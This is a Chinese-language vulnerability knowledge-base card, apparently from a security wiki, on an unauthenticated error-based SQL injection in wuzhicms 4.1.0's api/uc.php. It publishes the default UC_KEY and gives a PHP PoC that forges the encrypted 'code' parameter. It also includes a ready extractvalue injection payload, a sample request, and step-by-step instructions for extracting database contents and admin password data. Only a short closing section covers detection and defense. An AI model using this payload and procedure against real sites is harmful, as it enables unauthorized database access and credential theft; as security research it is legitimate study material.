---
id: web-generic-sqli-wuzhicms-uc-php-authcode-code-synlogin-username
title: wuzhicms api/uc.php 的 code 参数用默认 UC_KEY 做 authcode 解密与 parse_str：synlogin 分支 username 直拼 SQL 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: wuzhicms-uc-php-authcode-code-synlogin-sqli
tags:
- php
- wuzhicms
- sqli
- authcode
- ucenter
- error-based
- cms
- source-audit
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1367
  verified_at: '2026-12-18T16:00:01+08:00'
  notes: 已对照原文与截图核对：uc.php 30-37 行入口代码、_authcode DECODE 与 return substr($result,26)、UC_KEY 默认值 e063rbkHX22RAvIg（setting.WDnsW.php 第 96 行）、action 白名单与 synlogin 拼接、图 01 报错回显 wz_member/extractvalue/XPath ~root@localhost~、图 20 encode 脚本输出均一致；已将卡内 get_one sink 代码引用校正为截图 14 的实际写法（单引号串拼接 username）。原文『五指cms版本：4.1.0』为审计环境版本、未给受影响区间，affected_versions 留空正确；--force 理由（前台未授权 code 参数经 authcode 伪造进入 synlogin 的注入入口，与既有 get_list where 拼接卡的触发条件/PoC 不同）成立。
url: /docs/web/generic/sqli/web-generic-sqli-wuzhicms-uc-php-authcode-code-synlogin-username/
draft: false
kb_aliases:
- wuzhicms uc.php SQL注入
- wuzhicms authcode SQL注入
- UC_KEY 默认值 SQL注入
- uc.php code synlogin 注入
- wuzhicms UCenter 接口 SQL注入
---

## 一句话结论

wuzhicms 的 UCenter 接口 `www/api/uc.php` 用可逆的 authcode 保护 `code` 参数：用默认 UC_KEY（`e063rbkHX22RAvIg`）把 `time=<now>&action=synlogin&username=...` 加密生成 `code`，服务端 `_authcode($code,'DECODE',UC_KEY)` 解密后经 `parse_str` 展开成 `$get`，进入 `uc_note::synlogin()` 把 `$get['username']` 原样拼进 `get_one('member', 'username="'.$username.'"')`，形成未登录可打的报错型 SQL 注入。

## 原理

- `www/api/uc.php` 是 wuzhicms 与 UCenter 同步用户数据的接口，入口处没有登录校验，直接读取 `code`：

```php
$code = isset($GLOBALS['code']) ? $GLOBALS['code'] : '';
$get = $GLOBALS;
parse_str(_authcode($code, 'DECODE', UC_KEY), $get);
if(MAGIC_QUOTES_GPC) $get = _stripslashes($get);
if(empty($get)) exit('Invalid Request');
if(SYS_TIME - $get['time'] > 3600) exit('Authracation has expiried');
if($get['time']>SYS_TIME+3600) exit('Authracation time error');
```

- **authcode 是可逆加密**：`_authcode()` 是 Discuz 风格对称算法（取 4 字节 `$keyc` 前缀 + base64 + key 派生流 XOR），`DECODE` 时校验前 10 位时间戳与第 10-26 位 md5 校验和，通过后 `return substr($result, 26)` 返回原文；`ENCODE` 用同一个 key 能生成合法密文。知道 UC_KEY 即可伪造任意 `code`。
- **UC_KEY 有默认值**：在 `wuzhicms/caches/member/setting.WDnsW.php` 中为 `'uc_key' => 'e063rbkHX22RAvIg'`（示例/默认安装值）。
- **parse_str 把解密串展开为 $get**：解密字符串形如 `time=<时间戳>&action=synlogin&username=...`；`time` 只需在当前时间 ±3600 秒内即可过检查。
- **action 白名单进入 synlogin**：`in_array($get['action'], array('test','deleteuser','renameuser','gettag','synlogin','synlogout','updatepw','updatebadwords','updatehosts','updateapps','updateclient','updatecredit','getcreditsettings','updatecreditsettings'))` 后执行 `$action = $get['action']; echo $uc_note->$action($get, $post);`，选 `synlogin`。
- **注入 sink**：`synlogin($get, $post)` 中 `$username = $get['username']; $r = $this->member->db->get_one('member', 'username="'.$username.'"');`。username 拼在双引号字符串中，用 `"` 闭合后接 `and extractvalue(...)#` 注释掉尾部 ` LIMIT 0,1` 即可报错注入；`get_one` 出错时 wuzhicms 的 `halt()` 会把 SQL 与 MySQL 报错输出到页面。

## 触发条件

- 目标为 wuzhicms（文中版本 4.1.0）且 `api/uc.php` 公网可访问（接口无登录校验）。
- UC_KEY 为默认值或攻击者已知（默认 `e063rbkHX22RAvIg`，可在 `caches/member/setting.WDnsW.php` 确认）。
- MySQL 支持 `updatexml`/`extractvalue` 等报错函数（5.1+），且报错回显开启（wuzhicms 默认由 `halt()` 输出）。
- payload 的 `time` 在服务器当前时间 ±3600 秒内（本地 `time()` 现取即可）。

## 利用步骤

1. 确认目标存在 `www/api/uc.php`（直接访问不 404）。
2. 在本地用同一 `_authcode` 算法、以 UC_KEY（默认 `e063rbkHX22RAvIg`）ENCODE payload：
   `time=<当前时间戳>&action=synlogin&username=aa" and extractvalue(1,concat(0x7e,user()))#`，输出 urlencode 后作为 `code`。
3. 请求 `api/uc.php?code=<code>`，触发 `synlogin` → `get_one` 报错。
4. 页面回显 `XPATH syntax error: '~root@localhost~'` 类信息；换 `updatexml`/`extractvalue` 逐步读 `database()`、表名、`wz_admin` 口令等。
5. 若未成功：核对 time 是否过期、action 是否白名单内、引号闭合（此处是双引号上下文）。

## PoC

生成 code 的本地 PHP 脚本（`_authcode` 与 wuzhicms `api/uc.php` 内函数相同，Discuz 风格 XOR 加解密）：

```php
<?php
$payload = 'time='.time().'&action=synlogin&username=aa" and extractvalue(1,concat(0x7e,user()))#';
$code = _authcode($payload, 'encode', 'e063rbkHX22RAvIg'); // 需带同款 _authcode 实现
echo urlencode($code);
```

请求：

```
GET /wuzhicms/www/api/uc.php?code=<urlencode(code)> HTTP/1.1
Host: <target>
```

报错回显（实测形态）：

```
SELECT * FROM `wz_member` WHERE username="aa" and extractvalue(1,concat(0x7e,user()))# LIMIT 0,1
[msg]XPATH syntax error: '~root@localhost~'
```

## 变体与关联

- 变体：`action` 白名单中其他方法（renameuser/updatepw 等）同样接收 `$get`，可继续审计其拼接点；`username` 可换 `updatexml`/时间盲注。
- 变体：若 UC_KEY 被管理员改过，需先通过配置泄露/源码泄露拿到 UC_KEY（默认值只对默认安装有效）。
- 关联：[[web-generic-sqli-wuzhicms-get-list-where-concat-multi-entry]]（同 CMS 的 db 封装 where 拼接报错注入）、[[web-generic-sqli-opt-in-sanitizer-bypass-globals-concat]]（同 CMS 直接读 $GLOBALS 拼接 SQL 的 opt-in 过滤绕过）、[[web-generic-sqli-metinfo-authcode-encrypted-param-unanchored-email]]（他 CMS 的 authcode 加密参数注入）。
- 边界：`api/uc.php` 被删除/禁止访问、UC_KEY 已改为强随机值且无泄露、关闭报错回显时需改盲注。

## 检测与防御

- 删除不需要的 `api/uc.php` UCenter 接口或限制来源 IP；UC_KEY 使用强随机值并妥善存放（不要放在 Web 可读缓存）。
- 接口内对 `$get['username']` 使用参数化查询/转义，禁止字符串拼接。
- 检测：访问 `api/uc.php?code=` 的请求、报错日志出现 `username="aa" and extractvalue` 或 `XPATH syntax error`。
- 关闭 `display_errors`，`halt()` 不输出 SQL 原文。
